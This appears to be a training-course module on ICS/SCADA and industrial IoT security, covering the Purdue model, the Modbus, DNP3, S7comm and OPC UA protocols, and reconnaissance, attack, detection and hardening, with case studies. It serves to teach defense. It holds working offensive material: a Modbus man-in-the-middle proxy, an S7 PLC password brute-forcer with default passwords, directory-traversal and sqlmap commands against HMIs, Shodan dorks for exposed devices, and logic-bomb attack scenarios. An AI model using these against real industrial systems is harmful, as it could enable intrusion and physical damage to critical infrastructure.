# ICS/SCADA Security for IoT

## Module Overview

Industrial Control Systems (ICS) and Supervisory Control and Data Acquisition (SCADA) systems form the backbone of critical infrastructure. As these systems converge with IoT, new attack surfaces emerge that can have physical, real-world consequences.

**Prerequisites:** Modules 1-6, basic networking knowledge, understanding of industrial processes

**Learning Objectives:**
- Understand ICS/SCADA architecture and protocols
- Identify vulnerabilities in industrial IoT environments
- Perform safe security assessments on ICS networks
- Implement defense strategies for OT environments

---

## 1. ICS/SCADA Architecture

### 1.1 The Purdue Model

The Purdue Enterprise Reference Architecture defines ICS network segmentation:

```
Level 5: Enterprise Network
  - Corporate IT systems, email, ERP
  - Internet connectivity

Level 4: Business Planning & Logistics
  - IT/OT demilitarized zone (DMZ)
  - Historian servers, patch management

Level 3: Site Operations
  - SCADA servers, engineering workstations
  - Domain controllers for OT

Level 2: Area Supervisory Control
  - HMI (Human-Machine Interface)
  - Supervisory control systems

Level 1: Basic Control
  - PLCs (Programmable Logic Controllers)
  - RTUs (Remote Terminal Units)
  - Safety Instrumented Systems (SIS)

Level 0: Physical Process
  - Sensors, actuators, field devices
  - Physical process being controlled
```

### 1.2 Key Components

#### Programmable Logic Controllers (PLCs)
```
Common PLC Vendors:
- Siemens S7 series (S7-300, S7-400, S7-1200, S7-1500)
- Allen-Bradley / Rockwell (ControlLogix, CompactLogix)
- Schneider Electric (Modicon M340, M580)
- ABB (AC500)
- Mitsubishi (MELSEC)

PLC Architecture:
+------------------+
| CPU Module       | - Program execution
+------------------+
| Memory           | - Program storage
+------------------+
| I/O Modules      | - Digital/Analog inputs/outputs
+------------------+
| Communication    | - Ethernet, serial, fieldbus
+------------------+
| Power Supply     | - 24VDC typical
+------------------+
```

#### Human-Machine Interfaces (HMI)
```
HMI Functions:
- Process visualization and monitoring
- Alarm management
- Trend analysis and data logging
- Operator control interface

Common HMI Software:
- Siemens WinCC
- Wonderware InTouch
- GE iFIX
- Ignition by Inductive Automation
- Rockwell FactoryTalk View
```

#### SCADA Systems
```
SCADA Architecture:

[Remote Sites]          [Communication]        [Control Center]
+----------+           +-----------+          +------------+
| RTU/PLC  |<--Radio-->| Comm      |<--WAN--> | SCADA      |
| Sensors  |   Serial  | Network   |  TCP/IP  | Master     |
| Actuators|   Cell    |           |          | HMI        |
+----------+           +-----------+          | Historian  |
                                              +------------+
```

---

## 2. Industrial Protocols

### 2.1 Modbus

```
Modbus Protocol Overview:
- Originally serial (Modbus RTU/ASCII), now TCP/IP (Modbus TCP)
- Master-slave architecture
- Default port: 502 (TCP)
- NO built-in authentication or encryption

Modbus TCP Frame:
+----------+----------+--------+--------+----------+------+
| Trans ID | Proto ID | Length | Unit ID| Function | Data |
| 2 bytes  | 2 bytes  | 2 bytes| 1 byte | 1 byte   | var  |
+----------+----------+--------+--------+----------+------+

Common Function Codes:
- 01: Read Coils (digital outputs)
- 02: Read Discrete Inputs
- 03: Read Holding Registers
- 04: Read Input Registers
- 05: Write Single Coil
- 06: Write Single Register
- 15: Write Multiple Coils
- 16: Write Multiple Registers
```

#### Modbus Scanning with nmap
```bash
# Discover Modbus devices
nmap -p 502 --script modbus-discover 192.168.1.0/24

# Read Modbus device ID
nmap -p 502 --script modbus-discover --script-args modbus-discover.aggressive=true TARGET
```

#### Modbus Interaction with Python
```python
from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient('192.168.1.100', port=502)
client.connect()

# Read holding registers (start=0, count=10, unit=1)
result = client.read_holding_registers(0, 10, unit=1)
if not result.isError():
    print(f"Registers: {result.registers}")

# Read coils
coils = client.read_coils(0, 16, unit=1)
if not coils.isError():
    print(f"Coils: {coils.bits}")

# CAUTION: Write operations can affect physical processes
# client.write_register(0, 100, unit=1)  # Write value 100 to register 0
# client.write_coil(0, True, unit=1)     # Set coil 0 to ON

client.close()
```

### 2.2 DNP3 (Distributed Network Protocol 3)

```
DNP3 Overview:
- Used primarily in utilities (power, water)
- Master-outstation architecture
- Default port: 20000 (TCP/UDP)
- Supports unsolicited responses
- Optional Secure Authentication (SA v5)

DNP3 Frame Structure:
+-------+--------+------+--------+--------+---------+
| Start | Length | Ctrl | Dest   | Source | CRC     |
| 0x0564| 1 byte | 1    | 2 bytes| 2 bytes| 2 bytes |
+-------+--------+------+--------+--------+---------+

DNP3 Object Groups:
- Group 1: Binary Inputs
- Group 10: Binary Outputs
- Group 12: Control Relay Output Block (CROB)
- Group 30: Analog Inputs
- Group 40: Analog Outputs
- Group 50: Time and Date
```

### 2.3 EtherNet/IP and CIP

```
EtherNet/IP Overview:
- Common Industrial Protocol (CIP) over Ethernet
- Used by Rockwell/Allen-Bradley primarily
- Default port: 44818 (TCP), 2222 (UDP)
- Supports implicit (real-time) and explicit messaging

CIP Services:
- 0x01: Get Attributes All
- 0x0E: Get Attribute Single
- 0x10: Set Attribute Single
- 0x4B: Read Tag
- 0x4C: Write Tag
- 0x52: Read Tag Fragmented
```

### 2.4 S7comm (Siemens)

```
S7comm Overview:
- Proprietary Siemens protocol
- Runs over ISO-TSAP (port 102)
- Used with S7-300/400 series
- S7comm+ for S7-1200/1500 (encrypted)

S7comm Functions:
- 0x04: Read Variable
- 0x05: Write Variable
- 0x00: Setup Communication
- 0x28: PLC Stop
- 0x29: PLC Start (warm)
```

#### Siemens S7 Scanning
```bash
# Discover S7 devices
nmap -p 102 --script s7-info 192.168.1.0/24

# Using plcscan
python plcscan.py 192.168.1.100
```

### 2.5 OPC UA

```
OPC UA (Unified Architecture):
- Modern replacement for OPC Classic (DCOM-based)
- Platform-independent, built-in security
- Default port: 4840
- Supports encryption and authentication
- Information model based on nodes

OPC UA Security Modes:
- None: No security
- Sign: Message signing only
- SignAndEncrypt: Full security

OPC UA Security Policies:
- Basic128Rsa15 (deprecated)
- Basic256 (deprecated)
- Basic256Sha256 (recommended)
- Aes128_Sha256_RsaOaep
- Aes256_Sha256_RsaPss
```

---

## 3. ICS Vulnerability Assessment

### 3.1 Passive Reconnaissance

```bash
# Shodan searches for ICS devices
shodan search "port:502 modbus"
shodan search "port:102 s7comm"
shodan search "port:44818 EtherNet/IP"
shodan search "port:20000 dnp3"
shodan search "port:4840 opcua"
shodan search "Siemens S7" --fields ip_str,port,org,country

# Censys searches
censys search "services.port: 502 AND services.banner: modbus"
censys search "services.port: 47808 AND services.service_name: bacnet"

# Google Dorks for HMI/SCADA
# inurl:"Portal/Portal.mwsl" (Siemens WinCC)
# intitle:"Wonderware" inurl:suitelink
# inurl:"/view/view.shtml" (Axis cameras in plants)
```

### 3.2 Network Discovery

```bash
# Passive ICS protocol detection with Wireshark
# Display filters:
modbus
s7comm
cip
dnp3
opcua
bacnet

# Zeek/Bro ICS protocol detection
zeek -r capture.pcap local
cat modbus.log
cat dnp3.log

# Grassmarlin - passive ICS network mapping
# Analyzes PCAP files to identify ICS devices and protocols
grassmarlin &
```

### 3.3 Active Scanning (With Authorization)

```bash
# CAUTION: Active scanning can crash ICS devices
# Always get explicit written authorization
# Test on lab environment first
# Have rollback procedures ready

# Nmap ICS scripts (use with extreme caution)
nmap -sT -p 102,502,20000,44818,4840,47808 --script=banner TARGET

# Redpoint ICS Nmap scripts
nmap -p 44818 --script enip-info TARGET
nmap -p 102 --script s7-info TARGET
nmap -p 47808 --script bacnet-info TARGET

# Metasploit ICS modules
msfconsole
use auxiliary/scanner/scada/modbusdetect
set RHOSTS 192.168.1.0/24
run

use auxiliary/scanner/scada/modbus_findunitid
set RHOST 192.168.1.100
run
```

### 3.4 Vulnerability Identification

```bash
# ICS-CERT advisories search
# https://www.cisa.gov/news-events/ics-advisories

# Common ICS vulnerabilities:
# - Default/hardcoded credentials
# - Unencrypted protocols (Modbus, DNP3, S7comm)
# - Buffer overflows in PLC firmware
# - Path traversal in web HMIs
# - SQL injection in historian databases
# - Cross-site scripting in web-based HMIs
# - Denial of service via malformed packets
# - Man-in-the-middle on unencrypted comms

# Check for known CVEs
searchsploit "siemens s7"
searchsploit "allen-bradley"
searchsploit "schneider modicon"
searchsploit "wonderware"
```

---

## 4. ICS Attack Techniques

### 4.1 Man-in-the-Middle on Modbus

```python
# Modbus TCP MITM - For authorized testing only
# Intercepts and can modify Modbus traffic

import socket
import threading
import struct

class ModbusMITM:
    def __init__(self, listen_port, target_host, target_port):
        self.listen_port = listen_port
        self.target_host = target_host
        self.target_port = target_port
        
    def parse_modbus(self, data, direction):
        """Parse and log Modbus TCP frames"""
        if len(data) < 8:
            return data
            
        trans_id = struct.unpack('>H', data[0:2])[0]
        proto_id = struct.unpack('>H', data[2:4])[0]
        length = struct.unpack('>H', data[4:6])[0]
        unit_id = data[6]
        func_code = data[7]
        
        func_names = {
            1: 'Read Coils', 2: 'Read Discrete Inputs',
            3: 'Read Holding Registers', 4: 'Read Input Registers',
            5: 'Write Single Coil', 6: 'Write Single Register',
            15: 'Write Multiple Coils', 16: 'Write Multiple Registers'
        }
        
        print(f"[{direction}] Trans:{trans_id} Unit:{unit_id} "
              f"Func:{func_code} ({func_names.get(func_code, 'Unknown')})")
        
        # Log write operations
        if func_code in [5, 6, 15, 16]:
            print(f"  [!] WRITE OPERATION DETECTED: {data[8:].hex()}")
        
        return data
    
    def forward(self, src, dst, direction):
        while True:
            try:
                data = src.recv(4096)
                if not data:
                    break
                data = self.parse_modbus(data, direction)
                dst.send(data)
            except:
                break
    
    def start(self):
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(('0.0.0.0', self.listen_port))
        server.listen(5)
        print(f"[*] Listening on port {self.listen_port}")
        
        while True:
            client_sock, addr = server.accept()
            print(f"[+] Connection from {addr}")
            
            target_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            target_sock.connect((self.target_host, self.target_port))
            
            t1 = threading.Thread(target=self.forward, 
                                  args=(client_sock, target_sock, 'CLIENT->PLC'))
            t2 = threading.Thread(target=self.forward, 
                                  args=(target_sock, client_sock, 'PLC->CLIENT'))
            t1.start()
            t2.start()

# Usage: mitm = ModbusMITM(5020, '192.168.1.100', 502)
# mitm.start()
```

### 4.2 PLC Authentication Bypass

```python
# Siemens S7 Password Brute Force (authorized testing only)
import snap7

def s7_auth_test(target, passwords):
    client = snap7.client.Client()
    
    for password in passwords:
        try:
            client.connect(target, 0, 1)  # rack 0, slot 1
            client.set_session_password(password)
            print(f"[+] Valid password found: {password}")
            
            # Read CPU info
            info = client.get_cpu_info()
            print(f"  Module: {info.ModuleTypeName}")
            print(f"  Serial: {info.SerialNumber}")
            
            client.disconnect()
            return password
        except Exception as e:
            if "Wrong password" in str(e):
                continue
            print(f"[-] Error: {e}")
        finally:
            try:
                client.disconnect()
            except:
                pass
    
    return None

# Common ICS default passwords
default_passwords = [
    '', '0000', '1111', '1234', '4321',
    'admin', 'password', 'siemens', 'test',
    'guest', 'default', 'system'
]
```

### 4.3 HMI Exploitation

```bash
# Web-based HMI vulnerabilities

# Directory traversal
curl "http://HMI_IP/..%2f..%2f..%2fetc/passwd"
curl "http://HMI_IP/read?file=../../../../windows/win.ini"

# Default credentials on common HMIs
# Siemens WinCC: Administrator / (blank or 'admin')
# Wonderware: wwadmin / wonderware  
# GE iFIX: Administrator / (blank)
# Ignition: admin / password

# SQL injection on Historian databases
# Many historians use SQL Server or custom databases
sqlmap -u "http://HMI_IP/trend.asp?tag=*" --dbs

# XSS in web HMIs (can display false readings)
# <script>document.getElementById('temp').innerText='72F'</script>
```

---

## 5. ICS-Specific Attack Scenarios

### 5.1 Process Manipulation

```
Attack Scenario: Falsifying Sensor Readings

1. Reconnaissance
   - Map network, identify PLCs and HMIs
   - Capture normal Modbus traffic patterns
   - Identify which registers hold sensor values

2. Man-in-the-Middle Setup
   - ARP spoof between HMI and PLC
   - Intercept Modbus traffic

3. Value Manipulation
   - Modify register values in transit
   - HMI displays normal values (falsified)
   - PLC receives altered commands
   - Physical process deviates from expected

4. Impact
   - Operators see normal readings
   - Actual process is out of spec
   - Safety systems may not trigger
   - Physical damage possible

Defense:
- Network segmentation (Purdue Model)
- Encrypted protocols (OPC UA, Modbus/TLS)
- Process anomaly detection
- Independent safety systems
```

### 5.2 Logic Bomb in PLC

```
Attack Scenario: PLC Logic Modification

1. Gain access to engineering workstation
   - Phishing, credential theft, or exploit

2. Connect to PLC via engineering software
   - Upload modified ladder logic
   - Insert conditional logic bomb

3. Logic bomb triggers on condition
   - Time-based: activates at specific date
   - Process-based: triggers when value exceeds threshold
   - Command-based: activates on specific operator action

4. Impact
   - Altered process control
   - Safety system bypass
   - Equipment damage

Real-world example: Stuxnet
- Targeted Siemens S7-315/417 PLCs
- Modified uranium centrifuge speeds
- Replayed normal data to HMI
- Destroyed ~1,000 centrifuges

Defense:
- PLC program integrity monitoring
- Change detection on logic uploads
- Whitelisting of engineering workstations
- Physical key switches on PLCs
```

---

## 6. ICS Network Security Assessment

### 6.1 Network Architecture Review

```
Assessment Checklist:

[ ] Network segmentation (Purdue Model compliance)
[ ] Firewall rules between IT and OT
[ ] DMZ implementation between levels 3 and 4
[ ] Remote access controls (VPN, jump hosts)
[ ] Wireless network isolation
[ ] Serial-to-Ethernet converter security
[ ] Switch port security (no rogue devices)
[ ] Network monitoring and IDS deployment
[ ] Asset inventory completeness
[ ] Patch management process
```

### 6.2 Protocol Security Analysis

```bash
# Capture and analyze ICS protocols
tcpdump -i eth0 -w ics_capture.pcap port 502 or port 102 or port 44818

# Analyze with Wireshark
wireshark ics_capture.pcap &

# Check for:
# - Unencrypted protocols in use
# - Cleartext credentials
# - Unauthorized Modbus write commands
# - Unusual function codes
# - Traffic from unexpected sources
# - Protocol anomalies

# Zeek ICS protocol analysis
zeek -r ics_capture.pcap frameworks/files/extract-all-files
cat modbus.log | zeek-cut ts uid func_code | sort | uniq -c | sort -rn
```

### 6.3 Safety System Assessment

```
Safety Instrumented Systems (SIS) Review:

[ ] SIS on separate network from BPCS (Basic Process Control)
[ ] SIS uses dedicated controllers (not shared with process control)
[ ] SIS logic solver firmware is current
[ ] Engineering access to SIS is restricted and logged
[ ] SIS bypass/override procedures documented
[ ] Proof testing records current
[ ] SIS communication is read-only from BPCS
[ ] Physical emergency stops functional
[ ] SIS independence from DCS/SCADA verified

Triton/TRISIS reference:
- Targeted Schneider Triconex SIS controllers
- Attempted to disable safety systems
- Could have allowed unsafe operating conditions
- Discovered due to accidental plant trip
```

---

## 7. ICS/IoT Convergence Risks

### 7.1 IT/OT Convergence Attack Paths

```
Common convergence vulnerabilities:

1. Shared Networks
   - IT and OT on same VLAN
   - Flat network with no segmentation
   - Ransomware spreading from IT to OT

2. Cloud Connectivity
   - IIoT gateways connecting to cloud
   - Remote monitoring services
   - Exposed APIs for process data

3. Remote Access
   - VPN access to OT networks
   - TeamViewer/RDP to engineering workstations
   - Vendor remote maintenance connections

4. IoT Sensors in OT
   - Wireless vibration sensors
   - Smart pressure/temperature transmitters
   - Environmental monitoring IoT devices
   - These often have weaker security than traditional OT
```

### 7.2 Industrial IoT Gateway Assessment

```bash
# Common IIoT gateways to assess:
# - Siemens IOT2050
# - Advantech WISE
# - Moxa IIoT gateways
# - HMS Ewon Flexy
# - Red Lion FlexEdge

# Scan for common IIoT gateway ports
nmap -sT -p 80,443,502,1883,8883,4840,8080,8443 GATEWAY_IP

# Check MQTT broker (common for IIoT)
mosquitto_sub -h GATEWAY_IP -t '#' -v

# Check OPC UA endpoint
python3 -c "
from opcua import Client
client = Client('opc.tcp://GATEWAY_IP:4840')
client.connect()
print(client.get_endpoints())
client.disconnect()
"

# Check for exposed REST APIs
curl http://GATEWAY_IP/api/v1/data
curl http://GATEWAY_IP/api/v1/config
```

---

## 8. Defense and Hardening

### 8.1 Network Segmentation

```
Recommended ICS Network Architecture:

[Internet]
    |
[Enterprise Firewall]
    |
[Enterprise Network - Level 5]
    |
[IT/OT DMZ Firewall]
    |
[DMZ - Level 3.5]
  - Historian replica
  - Patch management
  - Remote access jump host
  - Data diode (one-way)
    |
[OT Firewall]
    |
[Control Network - Level 3]
  - SCADA servers
  - Engineering workstations
    |
[Process Network - Level 2]
  - HMIs
  - Supervisory controllers
    |
[Control Network - Level 1]
  - PLCs, RTUs
  - Safety systems (separate)
    |
[Field Devices - Level 0]
  - Sensors, actuators
```

### 8.2 Monitoring and Detection

```bash
# Deploy ICS-aware IDS
# Snort rules for Modbus
alert tcp any any -> any 502 (msg:"Modbus Write Single Coil";
  content:"|00 00|"; offset:2; depth:2;
  content:"|05|"; offset:7; depth:1;
  sid:1000001; rev:1;)

alert tcp any any -> any 502 (msg:"Modbus Write Multiple Registers";
  content:"|00 00|"; offset:2; depth:2;
  content:"|10|"; offset:7; depth:1;
  sid:1000002; rev:1;)

# Suricata ICS rules
# Download ET ICS ruleset
sudo suricata-update enable-source et/open
sudo suricata-update

# Process anomaly detection
# Monitor for:
# - Values outside normal operating range
# - Unusual rate of change in process variables
# - Commands from unexpected sources
# - Protocol anomalies (malformed packets)
# - New devices on the network
# - Changes to PLC programs
```

### 8.3 Hardening Checklist

```
ICS Hardening Best Practices:

1. Network
   [ ] Implement Purdue Model segmentation
   [ ] Deploy industrial firewalls at each level
   [ ] Use data diodes for one-way data flow
   [ ] Disable unnecessary ports and services
   [ ] Implement 802.1X port security

2. Devices
   [ ] Change all default credentials
   [ ] Disable unused protocols and services
   [ ] Enable PLC password protection
   [ ] Use key switches in RUN mode
   [ ] Keep firmware updated (with testing)

3. Access Control
   [ ] Implement role-based access
   [ ] Use multi-factor authentication
   [ ] Restrict engineering access
   [ ] Log all access and changes
   [ ] Use jump hosts for remote access

4. Monitoring
   [ ] Deploy ICS-aware IDS/IPS
   [ ] Monitor for unauthorized changes
   [ ] Implement log collection (SIEM)
   [ ] Track PLC program integrity
   [ ] Conduct regular security assessments
```

---

## 9. Lab Exercises

### Lab 9.1: Modbus Protocol Analysis
```
Objective: Analyze Modbus TCP traffic and identify operations

Setup:
1. Install OpenPLC Runtime on a Linux VM
2. Load a simple ladder logic program
3. Use ScadaBR or Ignition as HMI

Steps:
1. Capture traffic between HMI and OpenPLC
2. Identify read and write operations
3. Map register addresses to process variables
4. Attempt to read registers using pymodbus
5. Document all function codes observed

Tools: Wireshark, pymodbus, OpenPLC, ScadaBR
```

### Lab 9.2: ICS Network Mapping
```
Objective: Map an ICS lab network and identify devices

Setup:
1. Virtual ICS lab with multiple PLCs and HMIs
2. GRFICSv2 or SWaT dataset for analysis

Steps:
1. Passive network capture and protocol identification
2. Use Grassmarlin for network visualization
3. Identify device roles (PLC, HMI, historian)
4. Map communication patterns
5. Identify security gaps in architecture

Tools: Wireshark, Grassmarlin, Zeek, nmap
```

### Lab 9.3: HMI Vulnerability Assessment
```
Objective: Assess web-based HMI for common vulnerabilities

Setup:
1. Deploy Ignition (demo mode) or ScadaBR
2. Configure with simulated process data

Steps:
1. Enumerate the HMI web interface
2. Test for default credentials
3. Check for XSS vulnerabilities
4. Test for SQL injection in trend queries
5. Attempt directory traversal
6. Review session management

Tools: Burp Suite, SQLMap, browser dev tools
```

---

## 10. Real-World Case Studies

### Notable ICS Attacks
```
1. Stuxnet (2010)
   - Target: Iranian nuclear enrichment
   - Vector: USB drive -> Windows -> S7-315/417 PLCs
   - Impact: ~1,000 centrifuges destroyed
   - Technique: Modified PLC logic, replayed normal data

2. Ukraine Power Grid (2015, 2016)
   - Target: Ukrainian power distribution
   - Vector: Spearphishing -> BlackEnergy -> HMI control
   - Impact: ~230,000 customers without power
   - Technique: Opened breakers via HMI, wiped systems

3. Triton/TRISIS (2017)
   - Target: Schneider Triconex SIS in Saudi Arabia
   - Vector: IT network -> OT network -> SIS controller
   - Impact: Plant shutdown (SIS detected anomaly)
   - Technique: Injected code into SIS controller

4. Oldsmar Water Treatment (2021)
   - Target: Water treatment plant in Florida
   - Vector: TeamViewer remote access
   - Impact: Attempted to raise NaOH to dangerous levels
   - Technique: Remote desktop to HMI, changed setpoint

5. Colonial Pipeline (2021)
   - Target: Fuel pipeline operations
   - Vector: Compromised VPN credential
   - Impact: Pipeline shutdown, fuel shortages
   - Technique: Ransomware on IT side, OT shutdown precautionary
```

---

## References and Resources

```
Standards and Frameworks:
- IEC 62443 (Industrial Automation Security)
- NIST SP 800-82 (Guide to ICS Security)
- NERC CIP (Critical Infrastructure Protection)
- ISA/IEC 62443 Security Levels

Tools:
- GRFICSv2 (Virtual ICS lab)
- SWaT Dataset (Water treatment testbed data)
- OpenPLC (Open-source PLC)
- ScadaBR (Open-source SCADA)
- Grassmarlin (ICS network mapping)
- Redpoint Nmap Scripts (ICS scanning)
- Metasploit ICS modules

Community:
- CISA ICS-CERT Advisories
- SANS ICS Security Summit
- S4 Conference
- Dale Peterson's blog
- Dragos threat reports
```

---

*Next: [Smart Home Security](smart-home-security.md)*
